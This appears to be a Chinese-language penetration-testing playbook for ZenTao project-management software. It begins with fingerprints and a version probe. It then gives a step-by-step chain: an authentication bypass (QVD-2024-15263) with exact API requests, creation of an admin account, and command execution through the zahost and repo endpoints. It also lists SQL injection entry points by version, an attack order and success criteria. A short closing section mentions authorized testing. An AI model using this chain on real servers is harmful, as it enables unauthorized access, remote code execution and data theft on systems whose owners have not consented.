# 快打链产品篇：禅道（ZenTao PMS）

> 来源: round16 外部研究 2026-11-14（原料 research-quickchain-domestic §三（运维工作区 samples））。版本线四条：开源/企业(Biz)/旗舰(Max)/IPD，版本号互不相同（开源 18.11 ≈ 企业 8.11 ≈ 旗舰 4.11）。

## 1. 指纹（三对一）

| 特征 | 判定 |
|---|---|
| `app="易软天创-禅道系统"` / `icon_hash="53755730"` / `title="Login - ZenTao"` | 禅道 |
| `GET /index.php?mode=getconfig` | **版本探针**（官方认定的版本信息泄露缺陷）——返回 JSON 含版本号，决定打哪条 |
| 路径形态 | 根部署 `/<module>-<method>.html` 或 `?m=&f=`；子目录 `/zentao/`、`/zentaopms/www/` |

## 2. 高价值链（形态级）

### 2.1 标准链：QVD-2024-15263 认证绕过 → 建号 → 后台 RCE（几乎零前置，首选）
```
GET  /api.php?m=testcase&f=savexmindimport&HTTP_X_REQUESTED_WITH=XMLHttpRequest
     （关键：HTTP_X_REQUESTED_WITH 当【查询参数】传 → isAjaxRequest 误判 → deny() 把用户写进 session）→ 拿 zentaosid
GET  /api.php/v1/lists        （带 cookie）→ "status":"success" = 鉴权已绕
POST /api.php/v1/users        （带 cookie，JSON：account/password/realname/group:"2"）→ 建号
→ 登录后台 → POST /index.php?m=zahost&f=create（抓包改 extranet 参数拼命令）
          → 或 POST /index.php?m=repo&f=edit&repoID=..&client=..（需先建 repo 拿 repoID，SCM=Subversion）
```
- 影响：开源 16.0-18.11 / 企业 6.0-8.11 / 旗舰 2.4-4.11 / IPD 1.0-1.3；补丁 18.11.2（2024-05-30）
- 判别：建号返回 `"status":"success"` 且新号可登录=中；**只 200 但 body 是登录页=未中（最常见误判）**

### 2.2 前台 SQL 注入三档（按版本）
| 版本 | 链 |
|---|---|
| 21.1 / 21.4（最新） | `GET /index.php?m=search&f=index&words=1&type=all&zin=1`——`words` 直拼 `againstCond`（module/search/control.php） |
| < 20.2（两步链） | ① `POST /zentao/my-preference`（edition 改非 open、vision 写 payload）② `GET /zentao/product-<module>`（模块须在 workflow 表）触发 `vision` 拼接；尾部 `%23` 注释 + `/../../open/rnd` 保路径 |
| 16.5 / 17.4（老） | 登录处 `account` 注入（CNVD-2022-42853 家族） |
- 判别：布尔/时间稳定差异；搜索页正常返回无差异=假点

### 2.3 后台 RCE 补充
v18.0-18.10：repo `checkConnection` RCE（CVE-2024-24216，CVSS 9.8，需能操作 repo；触发请求未公开——只做可达性记录）。

### 2.4 补丁线速查（判「是否已修」）
18.11.2=修 15263；22.4.2（2026 线）=修 CNVD-C-2026-367141 命令执行（细节未公开）+ CNVD-B-2025-817916 注入；2026-10-22=PHP 运行时 PHP2Shell 补丁（非禅道自身代码）。

## 3. 链序

`mode=getconfig` 读版本 → <18.11.2 走标准链（15263→建号→zahost/repo RCE）→ 已修则按版本走注入档（21.x search / <20.2 两步 / 16-17 account）→ 拿到后台后 repo checkConnection。

## 4. 判别与定级

| 链 | 算中 | 定级 | 否决 |
|---|---|---|---|
| 15263 建号 | status:success + 新号可登 | 高危（未授权建号→RCE 链） | 200 回登录页 |
| zahost/repo RCE | 命令副作用（touch 验证/OOB） | 高危 | result:success 无副作用 |
| 注入三档 | 稳定差异 | 中高危（可拖库） | 无差异 |
| getconfig | 返回版本 | 低（指纹探针，不单独报） | — |
| doc 越权（CVE-2026-119645） | 低权限读到私有文档正文 | 中 | 只能枚举 id |

## 5. 纪律

- 建号用最小权限组，验证后报告注明账号用途（授权方需知情）；
- 注入只证明可拖库即收（对齐 injection-test 本枪纪律，不 --dump）；
- 子目录部署路径前缀别漏（`/zentao/api.php`）。
